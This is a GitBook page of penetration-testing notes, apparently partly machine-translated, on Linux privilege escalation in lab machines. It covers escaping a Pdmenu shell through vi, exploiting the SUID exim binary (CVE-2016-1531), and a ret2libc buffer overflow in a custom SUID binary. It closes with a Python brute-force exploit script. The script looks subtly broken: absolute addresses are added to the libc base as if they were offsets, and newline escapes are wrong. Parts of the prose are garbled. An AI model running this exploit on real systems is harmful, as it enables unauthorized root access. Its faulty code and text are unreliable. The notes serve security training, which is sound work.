---
description: >-
  Custom Linux buffer overflow notes for building exploits, controlling execution flow,
  crafting payloads, and documenting memory corruption methodology.
icon: folder-tree
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Custom

## First example of custom binary (Pdmenu/exim):

<details>

<summary>Download the machine <a href="https://www.vulnhub.com/entry/pluck-1,178/"><strong>pluck</strong></a></summary>



</details>

> The first example focuses on exploiting the legitimate exim-4.84-7 binary, which has a vulnerability identified as CVE-2016-1531. This vulnerability allows an attacker to execute commands with privileges by abusing certain environment variables.

* In this case, when we access the user Paul, a **Pdmenu** is assigned to him with certain functionalities (directory listing, file editing, ping launch, etc.):

<figure><img src="../../../.gitbook/assets/Pasted image 20231209172544.png" alt=""><figcaption></figcaption></figure>

* To escape this menu, we **edit a file**, for example (etc/host):

<figure><img src="../../../.gitbook/assets/Pasted image 20231209172946.png" alt=""><figcaption></figcaption></figure>

* In this case, **vi** is used as a text editor:

<figure><img src="../../../.gitbook/assets/Pasted image 20231209173200.png" alt=""><figcaption></figcaption></figure>

* Looking at **gtfobins**, if we filter by vi, we get the commands to exit Pdmenu and **execute a shell**:

<figure><img src="../../../.gitbook/assets/Pasted image 20231209173133.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/Pasted image 20231209173418.png" alt=""><figcaption></figcaption></figure>

* We filter **SUID** files and find one called exim:

<figure><img src="../../../.gitbook/assets/Pasted image 20231209174441.png" alt=""><figcaption></figcaption></figure>

* With the **searchsploit** tool, we search for possible vulnerabilities for this binary:

<figure><img src="../../../.gitbook/assets/Pasted image 20231209174714.png" alt=""><figcaption></figcaption></figure>

* Now download the script and serve it with **python3** so it can be loaded after the machine is compromised:

<figure><img src="../../../.gitbook/assets/Pasted image 20231209175228.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/Pasted image 20231209175737.png" alt=""><figcaption></figcaption></figure>

* We execute the script and indeed the vulnerability of this binary is exploited, we thus obtain **root access**:<br>

    <figure><img src="../../../.gitbook/assets/Pasted image 20231209175803.png" alt=""><figcaption></figcaption></figure>

## Second example (buffer overflow):

<details>

<summary><strong>Download the vulnerable</strong> <a href="https://releases.ubuntu.com/16.04/"><strong>Ubuntu</strong></a> <strong>machine</strong></summary>



</details>

<details>

<summary><strong>Install the tool</strong> <a href="https://github.com/longld/peda"><strong>Peda</strong></a></summary>



</details>

> The second example concerns a **Buffer Overflow** in a custom [binaire](https://hack4u.io/wp-content/uploads/2023/04/custom) on a 32-bit Linux machine with active protections and ASLR enabled. In this case, we will focus on operating a ret2libc in a binary that has SUID permissions and is owned by root. Through buffer overflow, we will demonstrate how to inject privileged commands and, therefore, elevate user privileges.

***Buffer Overflow** involves overwriting certain system registers, and since the binary is created by the user and belongs to the root group, **it will run as a privileged user**:

<figure><img src="../../../.gitbook/assets/Pasted image 20231211001742.png" alt=""><figcaption></figcaption></figure>

* The binary called "custom" expects a **string input** and when it is executed, nothing happens:

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/Pasted image 20231210210536.png" alt=""><figcaption></figcaption></figure></div>

* But if we enter a **very long string**, it returns an error (core dumped):

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/Pasted image 20231210210632.png" alt=""><figcaption></figcaption></figure></div>

We send a **short string** of AAAAAAAA and no **errors appear**:

* To analyze the binary in depth, we will use the **gdb-peda** tool.

<figure><img src="../../../.gitbook/assets/Pasted image 20231210220021.png" alt=""><figcaption></figcaption></figure>

* But if we send **many characters**, we get the following error:

<figure><img src="../../../.gitbook/assets/Pasted image 20231210220122.png" alt=""><figcaption></figcaption></figure>

1. The first thing to do is to **determine the total number of strings** needed to overwrite the register (EIP).
* The first method consists of using a **motif (pattern)** that creates a chain **spatially designed** (in these cases, 300 characters) that our executions in the binary:

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/Pasted image 20231210221314.png" alt=""><figcaption></figcaption></figure></div>

* In the response of **EIP**, we know that the **lower visible chain** is "AA8A":

<figure><img src="../../../.gitbook/assets/Pasted image 20231210221446.png" alt=""><figcaption></figcaption></figure>

* The **automatic** mode of the faire is with the `pattern offset $eip` command:

<figure><img src="../../../.gitbook/assets/Pasted image 20231210222404.png" alt=""><figcaption></figcaption></figure>

* To check this, we use **python3** by sending 112 A characters plus then final 4B:

```bash
r $(python3 -c 'print("A"*112 + "B"*4)')
```

* In effect, we now confirm the tail thanks to **EIP** which detects the 4 derniers B:

<figure><img src="../../../.gitbook/assets/Pasted image 20231210222818.png" alt=""><figcaption></figcaption></figure>

2. Once we know the maximum number of strings, we **check the ASLR** which will determine if there is **randomness in the memory addresses** or not:

/- With the following command we filter the strings we are interested in specifically to run the binary 10 times to see if it changes each time and to see if the **C library** is random or not:

It is indeed "random"

<figure><img src="../../../.gitbook/assets/Pasted image 20231210225447.png" alt=""><figcaption></figcaption></figure>

3. The problem with these **32-bit** binaries is often that if we run for example now **1000 times** A and filter by a fixed string, we see that each time, **it will repeat at least once**:

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/Pasted image 20231210230609.png" alt=""><figcaption></figcaption></figure></div>

4. The objective now is to first find **EIP** strings (**system + exit + bin/_sh**), which will always be fixed and necessary to execute a **Bash as root** as in the following example but in Python:

    <br>

    <figure><img src="../../../.gitbook/assets/Pasted image 20231210232052.png" alt=""><figcaption></figcaption></figure>

* We create a **breakpoint** so that the program flow stops at hand:

<figure><img src="../../../.gitbook/assets/Pasted image 20231210232517.png" alt=""><figcaption></figcaption></figure>

* We inject the **EIP** of (system/exit/bin/_sh):<br>

    <figure><img src="../../../.gitbook/assets/Pasted image 20231210232655.png" alt=""><figcaption></figcaption></figure>

5. Once we see that there is **random**, we will need to use **brute force** until the **base/_libc/_addr** is equal to the desired value:

/- With the following we will see the **libraries that are running** (in this case **libc.so**):

<figure><img src="../../../.gitbook/assets/Pasted image 20231210225034.png" alt=""><figcaption></figcaption></figure>

* With **readelf**, our filters for the library and search for the variables injected ahead, which are (**exit and system**) with the codes:

<figure><img src="../../../.gitbook/assets/Pasted image 20231210234310.png" alt=""><figcaption></figcaption></figure>

* And to find the string **/bin/sh**, we do the following, adding a **0x00** at the beginning:

<figure><img src="../../../.gitbook/assets/Pasted image 20231210234828.png" alt=""><figcaption></figcaption></figure>

The following Python3 script will **automate all the brute force** until **base/_libc/_addr** is the same:

```python
#!/usr/bin/python3

import subprocess
from struct import pack 
import sys 

offset = 112
before_eip = b"A" * 112

# ret2libc -> system + exit + bin_sh

base_libc_addr = 0xb7595000

system_addr_off = 0xb7d86db0
exit_addr_off = 0xb7d7a9e0
bin_sh_addr_off = 0xb7ea7b2b

system_addr = pack("<L", base_libc_addr + system_addr_off)
exit_addr = pack("<L", base_libc_addr + exit_addr_off)
bin_sh_addr = pack("<L", base_libc_addr + bin_sh_addr_off)

payload = before_eip + system_addr + exit_addr + bin_sh_addr

while True:
    result = subprocess.run(["sudo", "/usr/bin/custom", payload])

    if result.returncode == 0:
        print("/n/n [+] Exiting.../n")
        sys.exit(0)
```

<figure><img src="../../../.gitbook/assets/Pasted image 20231211003326.png" alt=""><figcaption></figcaption></figure>
